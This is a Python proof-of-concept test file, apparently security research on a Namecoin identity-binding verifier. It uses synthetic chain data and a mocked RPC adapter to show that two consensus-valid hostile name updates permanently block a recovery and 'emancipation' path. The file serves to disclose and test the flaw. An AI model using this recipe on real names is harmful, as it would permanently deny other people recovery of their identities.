"""PoC 1: Hostile B_1 2-tx consensus-valid permanent brick of 0x0c recovery & State-4 emancipation
via unsupported_script (P2PKH / P2WSH(OP_TRUE)) -> unknown_unspent_spk (P2WPKH / P2WSH).

Tests BOTH:
  (A) Direct Tier1Verifier with ChainView strictly validated against chainview.schema.json + schemas/*.json
  (B) End-to-end ColdNamecoinObserver.build_chain_view() generating the exact ChainView from raw Namecoin Core RPC data!
"""
from __future__ import annotations

import sys
from pathlib import Path
_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

import copy
from _harness_s2 import (
    DER_SIG_ALL,
    GENESIS_MAIN,
    GENESIS_REGTEST,
    add_confirmed_tx,
    add_name_lineage,
    append_name_update,
    assert_chainview_schema_valid,
    bh,
    build_autonomous_origin_env,
    h32,
    kp,
    nca,
    sl,
    spend_input_for_policy,
    sv,
)


def _setup_ward_0x0c_recovery_scenario():
    # Ward (human minor) reaches majority T and executes valid 78B 0x0c recovery onto clean B_2 + adult self-update!
    # Also works identically for autonomous origin 0x0c recovery.
    tip_h = 749000
    env = build_autonomous_origin_env(
        tag="p1",
        tip_h=tip_h,
        min_h=748000,
        h_origin=748100,
        h_fu=748110,
        h_bind=748120,
        recovery_delay=144,
        with_recovery=True,
        with_ward=True,
        majority_unix=1749000000,  # reached before h_promo!
    )
    cv = env["cv"]
    oid = env["oid"]
    # Set tip_median_time_past & credible_utc_interval after majority
    maj_t = 1749000000
    cv["credible_utc_interval"] = [maj_t + 100000, maj_t + 100010]
    # Ensure block_times at h_promo (748500 + 144 = 748644) >= maj_t
    for h in range(748500, tip_h + 1):
        cv["block_times"][str(h)] = maj_t + 1000 + (h - 748500) * 600
    cv["tip_median_time_past"] = cv["block_times"][str(tip_h)]

    # Clean recovery target B_2 registered at 748490, self-funded with link.origin = oid, fresh adult key K_adult
    k_b2 = kp("p1-b2-adult")
    b2_reg_tx = h32("p1-b2-reg")
    add_name_lineage(
        cv,
        "id/p1-b2",
        b2_reg_tx,
        k_b2["owner_pol"],
        {"link": {"origin": oid}},
        first_h=748490,
        upd_h=748650,  # adult self-update completing State-4 emancipation!
    )
    b2_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS_MAIN,
        "origin_id": oid,
        "seq": 2,
        "binding_mode": "recovery",
        "name": "id/p1-b2",
        "registration": {"txid": b2_reg_tx, "vout": 0},
        "owner_policy": k_b2["owner_pol"],
        "supersedes_binding_id": env["b1_id"],
        "next_recovery_vout": 1,
        "next_recovery_policy": env["both_pol"],
    }
    b2_id = sl.object_id(b2_obj)
    rec_tx = h32("p1-rec-0c")
    cv["txs"][env["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rec_tx
    add_confirmed_tx(
        cv,
        rec_tx,
        748500,
        {"1": {"script_pubkey_hex": env["both_spk"].hex(), "value_sat": 1000}},
        inputs=[spend_input_for_policy(cv, env["rseal_tx"], 0, env["both_pol"])],
        opreturn_hex=sl.encode_opreturn(0x0C, b2_id, reg_txid_hex=b2_reg_tx, reg_vout=0).hex(),
    )
    ob = copy.deepcopy(env["ob"])
    ob["recovery_bindings"] = [b2_obj]
    return env, cv, ob, b2_id


def test_direct_verifier():
    env, cv_base, ob, b2_id = _setup_ward_0x0c_recovery_scenario()
    v = env["v"]

    # --- NEGATIVE CONTROL: Hostile B_1 transfers ONLY to legacy P2PKH (1 hostile tx, D20-DEC-5) ---
    cv_neg = copy.deepcopy(cv_base)
    p2pkh_spk = bytes.fromhex("76a914" + "aa" * 20 + "88ac")
    append_name_update(
        cv_neg,
        cv_neg["names"]["id/p1-b1"],
        "id/p1-b1",
        h32("p1-b1-p2pkh"),
        748200,
        {"kind": "unsupported_script"},
        b"\xff\xfe",  # even non-UTF-8 value!
        sighash_bytes=[1],
        raw_trailing_spk=p2pkh_spk,
    )
    assert_chainview_schema_valid(cv_neg)
    st_neg, err_neg = v.verify_origin_and_status(ob, sv.ChainView(cv_neg))
    assert err_neg is None and st_neg is not None, f"Negative control failed: {err_neg}"
    assert st_neg["capacity"] == "autonomous" and st_neg["binding"]["name"] == "id/p1-b2"
    print(f"[NEGATIVE CONTROL PASS] 1-tx hostile P2PKH on B_1 -> 0x0c recovery & State-4 emancipation SUCCEEDS: capacity={st_neg['capacity']}, active={st_neg['binding']['name']}")

    # --- POSITIVE EXPLOIT (A): Hostile B_1 does 2 consensus-valid txs: P2PKH -> unspent P2WPKH (unknown_unspent_spk) ---
    cv_exp = copy.deepcopy(cv_neg)
    unspent_p2wpkh = "0014" + "bb" * 20
    append_name_update(
        cv_exp,
        cv_exp["names"]["id/p1-b1"],
        "id/p1-b1",
        h32("p1-b1-unspent-sw"),
        748201,
        {"kind": "unknown_unspent_spk", "spk_hex": unspent_p2wpkh},
        {},
        sighash_bytes=[],  # spent from legacy P2PKH (empty witness)
    )
    assert_chainview_schema_valid(cv_exp)
    st_exp, err_exp = v.verify_origin_and_status(ob, sv.ChainView(cv_exp))
    assert st_exp is None and err_exp == "ORIGIN_STATUS_INCOMPLETE", f"Expected ORIGIN_STATUS_INCOMPLETE brick, got: {(st_exp, err_exp)}"
    print(f"[POSITIVE EXPLOIT (A) CONFIRMED] 2-tx hostile B_1 (P2PKH -> unspent P2WPKH, history_truncated=False) PERMANENTLY BRICKS 0x0c recovery & State-4 emancipation: {(st_exp, err_exp)}")


def test_end_to_end_adapter_to_verifier():
    """Prove ColdNamecoinObserver.build_chain_view() verbatim produces this exact ChainView from raw Namecoin Core RPCs."""
    k_b1 = kp("e2e-b1")
    b100, b101, b102 = bh(100), bh(101), bh(102)
    tx_fu = h32("e2e-fu")
    tx_u1 = h32("e2e-u1-p2wsh-optrue")
    tx_u2 = h32("e2e-u2-unspent-p2wsh")
    op_true_ws = b"\x51"
    p2wsh_optrue = b"\x00\x20" + sl.sha256(op_true_ws)
    unspent_p2wsh = b"\x00\x20" + bytes.fromhex("cc" * 32)

    raw_txs = {
        tx_fu: {
            "txid": tx_fu, "version": 0x7100, "blockhash": b100, "confirmations": 3,
            "vin": [],
            "vout": [{"n": 0, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", k_b1["spk"], name=b"id/victim", rand=b"\x01" * 20, value=b"{}").hex()}}],
        },
        tx_u1: {
            "txid": tx_u1, "version": 0x7100, "blockhash": b101, "confirmations": 2,
            "vin": [{"txid": tx_fu, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [DER_SIG_ALL, k_b1["cpk"]]}],
            "vout": [{"n": 0, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", p2wsh_optrue, name=b"id/victim", value=b"{}").hex()}}],
        },
        tx_u2: {
            "txid": tx_u2, "version": 0x7100, "blockhash": b102, "confirmations": 1,
            "vin": [{"txid": tx_u1, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [op_true_ws.hex()]}],
            "vout": [{"n": 0, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", unspent_p2wsh, name=b"id/victim", value=b"{}").hex()}}],
        },
    }
    hdrs = {
        b100: {"hash": b100, "height": 100, "time": 1750000000, "mediantime": 1749999900, "confirmations": 3},
        b101: {"hash": b101, "height": 101, "time": 1750000600, "mediantime": 1750000500, "confirmations": 2},
        b102: {"hash": b102, "height": 102, "time": 1750001200, "mediantime": 1750001100, "confirmations": 1},
    }
    bh_map = {100: b100, 101: b101, 102: b102}

    def rpc(method: str, *args):
        if method == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 102, "headers": 102, "bestblockhash": b102, "initialblockdownload": False, "mediantime": 1750001100}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": 102}}
        if method == "getblockhash":
            h = int(args[0])
            return GENESIS_REGTEST if h == 0 else bh_map[h]
        if method == "getblockheader":
            return hdrs[args[0]]
        if method == "getrawmempool":
            return []
        if method == "getrawtransaction":
            return raw_txs[args[0]]
        if method == "name_history":
            if args[0] == "id/victim":
                return [
                    {"txid": tx_fu, "vout": 0, "height": 100},
                    {"txid": tx_u1, "vout": 0, "height": 101},
                    {"txid": tx_u2, "vout": 0, "height": 102},
                ]
            raise RuntimeError("-4: name not found")
        if method == "gettxout":
            return None
        raise RuntimeError(f"unexpected rpc {method} {args}")

    obs = nca.ColdNamecoinObserver(
        rpc, [("peer-1", rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True
    )
    built_cv = obs.build_chain_view(extra_names=["id/victim"])
    assert_chainview_schema_valid(built_cv)
    rec = built_cv["names"]["id/victim"]
    assert rec.get("history_truncated", False) is False
    assert rec["updates"][1]["owner_policy"] == {"kind": "unsupported_script"}
    assert rec["updates"][2]["owner_policy"] == {"kind": "unknown_unspent_spk", "spk_hex": unspent_p2wsh.hex()}

    v_rt = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=GENESIS_REGTEST)
    cls2 = v_rt._classify_name_update_authorship(rec["updates"], 2)
    assert cls2["status"] == "unavailable", f"Expected unavailable, got {cls2}"
    print(f"[POSITIVE EXPLOIT (B) ADAPTER E2E CONFIRMED] ColdNamecoinObserver emits history_truncated=False, u1=unsupported_script, u2=unknown_unspent_spk -> _classify_name_update_authorship(u2)={cls2}")


if __name__ == "__main__":
    test_direct_verifier()
    test_end_to_end_adapter_to_verifier()
    print("ALL POC_01 ASSERTIONS PASSED")
